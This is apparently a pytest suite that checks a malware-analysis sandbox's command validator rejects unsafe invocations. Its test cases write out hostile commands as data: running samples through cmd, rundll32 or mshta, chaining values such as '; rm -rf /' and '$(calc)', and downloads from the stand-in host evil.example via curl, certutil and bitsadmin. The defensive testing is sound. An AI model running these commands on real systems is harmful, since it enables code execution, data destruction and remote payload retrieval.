"""Adversarial tests for the sample-as-data guardrail.

The POINT of validate.py is REJECTION. These tests exist to prove that every
known way to turn an analysis command into code execution (or a network call)
is blocked. A green run here is a load-bearing safety claim — treat a failure
as a security incident, not a flaky test.
"""

import pytest

from core.runner.validate import (
    ALLOWED_TOOLS,
    UnsafeCommandError,
    assert_safe_command,
)

# A canonical, correctly-defanged sample reference: <sha256>.bin under a case dir.
HASH = "a" * 64
SAMPLE = f"C:/cases/001-{ 'a'*12 }/sample/{HASH}.bin"


# --------------------------------------------------------------------------- #
# Safe commands — these MUST pass (sample appears only as a data argument)     #
# --------------------------------------------------------------------------- #
SAFE_CASES = [
    ("strings", ["strings.exe", SAMPLE]),
    ("strings", ["Strings.EXE", SAMPLE]),  # case-insensitive binary name
    ("floss", ["floss.exe", "-j", SAMPLE]),
    ("triage", ["diec.exe", "--json", SAMPLE]),
    ("triage", ["sigcheck.exe", "-nobanner", "-a", "-h", SAMPLE]),
    ("capa", ["capa.exe", "-j", SAMPLE]),
    ("yara", ["yara64.exe", "-r", "C:/rules/index.yar", SAMPLE]),
    (
        "ghidra",
        [
            "C:/ghidra/support/analyzeHeadless.bat",
            "C:/cases/001-aaaaaaaaaaaa/ghidra_proj",
            "proj",
            "-import",
            SAMPLE,
            "-postScript",
            "GhidraExport.java",
        ],
    ),
    ("dotnet", ["ilspycmd", SAMPLE, "-o", "C:/cases/001-aaaaaaaaaaaa/decompilation"]),
    ("peinfo", ["python", "C:/agent-helpers/peinfo_helper.py", SAMPLE]),
]


@pytest.mark.parametrize("tool,argv", SAFE_CASES)
def test_safe_commands_pass(tool, argv):
    # Should not raise.
    assert_safe_command(tool, argv, SAMPLE)


# --------------------------------------------------------------------------- #
# Unsafe: executing the sample directly                                        #
# --------------------------------------------------------------------------- #
EXEC_SAMPLE_CASES = [
    ("strings", [SAMPLE]),                       # sample as argv[0]
    ("strings", [SAMPLE, "--whatever"]),
    ("triage", ["cmd.exe", "/c", SAMPLE]),
    ("triage", ["cmd", "/c", SAMPLE]),
    ("triage", ["%COMSPEC%", "/c", SAMPLE]),
    ("dotnet", ["python", SAMPLE]),              # python running the sample as a script
    ("ghidra", ["rundll32.exe", f"{SAMPLE},Main"]),
    ("ghidra", ["regsvr32", "/s", SAMPLE]),
    ("triage", ["wscript.exe", SAMPLE]),
    ("triage", ["cscript", SAMPLE]),
    ("triage", ["mshta", SAMPLE]),
]


@pytest.mark.parametrize("tool,argv", EXEC_SAMPLE_CASES)
def test_execute_sample_blocked(tool, argv):
    with pytest.raises(UnsafeCommandError):
        assert_safe_command(tool, argv, SAMPLE)


# --------------------------------------------------------------------------- #
# Unsafe: shell interpreters / execute verbs anywhere                         #
# --------------------------------------------------------------------------- #
INTERPRETER_CASES = [
    ("strings", ["powershell", "-c", "ls"]),
    ("strings", ["powershell.exe", "-Command", f"Start-Process {SAMPLE}"]),
    ("strings", ["pwsh", "-Command", "Get-Process"]),
    ("strings", ["POWERSHELL.EXE", "-enc", "ZQBjAGgAbwA="]),
    ("strings", ["sh", "-c", f"./{HASH}.bin"]),
    ("strings", ["bash", "-c", "id"]),
    ("strings", ["strings.exe", SAMPLE, "Start-Process", "calc"]),
    ("strings", ["strings.exe", SAMPLE, "Invoke-Item", SAMPLE]),
    ("strings", ["strings.exe", "Invoke-Expression", "calc"]),
]


@pytest.mark.parametrize("tool,argv", INTERPRETER_CASES)
def test_interpreters_and_verbs_blocked(tool, argv):
    with pytest.raises(UnsafeCommandError):
        assert_safe_command(tool, argv, SAMPLE)


# --------------------------------------------------------------------------- #
# Unsafe: shell chaining / metacharacters (command injection)                 #
# --------------------------------------------------------------------------- #
METACHAR_CASES = [
    ("strings", ["strings.exe", SAMPLE, "&&", "calc.exe"]),
    ("strings", ["strings.exe", SAMPLE, "||", "calc.exe"]),
    ("strings", ["strings.exe", SAMPLE, ";", "rm", "-rf", "/"]),
    ("strings", ["strings.exe", SAMPLE, "|", "sh"]),
    ("strings", ["strings.exe", f"{SAMPLE} & start {SAMPLE}"]),
    ("yara", ["yara64.exe", "$(calc)", SAMPLE]),
    ("yara", ["yara64.exe", "`calc`", SAMPLE]),
    ("yara", ["yara64.exe", "${IFS}", SAMPLE]),
    ("strings", ["strings.exe", SAMPLE, "\n", "calc.exe"]),
    ("strings", ["strings.exe", "out>file", SAMPLE]),
]


@pytest.mark.parametrize("tool,argv", METACHAR_CASES)
def test_shell_metacharacters_blocked(tool, argv):
    with pytest.raises(UnsafeCommandError):
        assert_safe_command(tool, argv, SAMPLE)


# --------------------------------------------------------------------------- #
# Unsafe: network egress verbs                                                #
# --------------------------------------------------------------------------- #
NETWORK_CASES = [
    ("strings", ["curl", "http://evil.example", SAMPLE]),
    ("strings", ["curl.exe", "-o", "x", "http://evil.example"]),
    ("strings", ["wget", "http://evil.example"]),
    ("strings", ["certutil", "-urlcache", "-f", "http://evil.example", "out"]),
    ("strings", ["bitsadmin", "/transfer", "j", "http://evil.example", "out"]),
    ("strings", ["powershell", "-c", "Invoke-WebRequest http://evil.example"]),
    ("strings", ["strings.exe", SAMPLE, "Invoke-WebRequest", "http://x"]),
]


@pytest.mark.parametrize("tool,argv", NETWORK_CASES)
def test_network_verbs_blocked(tool, argv):
    with pytest.raises(UnsafeCommandError):
        assert_safe_command(tool, argv, SAMPLE)


# --------------------------------------------------------------------------- #
# Unsafe: unknown tool / unknown binary / python misuse / bad sample ref      #
# --------------------------------------------------------------------------- #
def test_unknown_logical_tool_blocked():
    with pytest.raises(UnsafeCommandError):
        assert_safe_command("evil", ["strings.exe", SAMPLE], SAMPLE)


def test_unknown_argv0_binary_blocked():
    with pytest.raises(UnsafeCommandError):
        assert_safe_command("strings", ["calc.exe", SAMPLE], SAMPLE)


# A drive-relative path has no separator, so _basename must return it whole.
# ntpath.basename("C:python.exe") is "python.exe", which is on the allow-list:
# swapping the helper for the stdlib would let these through.
@pytest.mark.parametrize("argv0", ["C:python.exe", "C:yara.exe", "D:strings.exe"])
def test_drive_relative_argv0_is_not_reduced_to_an_allowed_basename(argv0):
    with pytest.raises(UnsafeCommandError):
        assert_safe_command("peinfo", [argv0, "peinfo_helper.py", SAMPLE], SAMPLE)


PYTHON_MISUSE_CASES = [
    ["python", "-c", "import os; os.system('calc')"],
    ["python", "-", ],                       # read script from stdin
    ["python", "-m", "http.server"],
    ["python", "peinfo_helper.py"],          # missing the .py via a flag-like? still must have sample later
    ["python"],                              # no script at all
    ["python", SAMPLE],                      # sample as the script
]


@pytest.mark.parametrize("argv", PYTHON_MISUSE_CASES)
def test_python_must_run_a_py_helper(argv):
    with pytest.raises(UnsafeCommandError):
        assert_safe_command("peinfo", argv, SAMPLE)


def test_python_rejects_unknown_dot_py_script():
    # A .py script that isn't one of the runner's known helpers must be rejected,
    # even though it satisfies the "ends with .py" check.
    with pytest.raises(UnsafeCommandError):
        assert_safe_command(
            "triage",
            ["python", "C:/cases/001/attacker_dropped.py", SAMPLE],
            SAMPLE,
        )


def test_python_accepts_known_helper():
    assert_safe_command(
        "triage",
        ["python", "C:/agent-helpers/hash_helper.py", SAMPLE],
        SAMPLE,
    )


BAD_SAMPLE_REFS = [
    "C:/cases/001/sample/notahash.exe",
    "C:/cases/001/sample/evil.bin",          # not 64 hex chars
    "C:/cases/001/sample/" + "a" * 63 + ".bin",
    "; rm -rf /",
    "",
    "C:/cases/001/sample/evil" + "a" * 64 + ".bin",       # prefixed basename
    "C:/cases/001/sample/cmd.exe_" + "a" * 64 + ".bin",   # prefixed basename
]


@pytest.mark.parametrize("bad_sample", BAD_SAMPLE_REFS)
def test_malformed_sample_ref_blocked(bad_sample):
    with pytest.raises(UnsafeCommandError):
        assert_safe_command("strings", ["strings.exe", bad_sample], bad_sample)


def test_empty_argv_blocked():
    with pytest.raises(UnsafeCommandError):
        assert_safe_command("strings", [], SAMPLE)


def test_allowed_tools_is_the_expected_closed_set():
    # Guard against silent expansion of the allow-list.
    assert ALLOWED_TOOLS == {
        "triage", "strings", "floss", "peinfo", "capa", "yara", "ghidra", "dotnet",
        "decode", "unpack",
    }
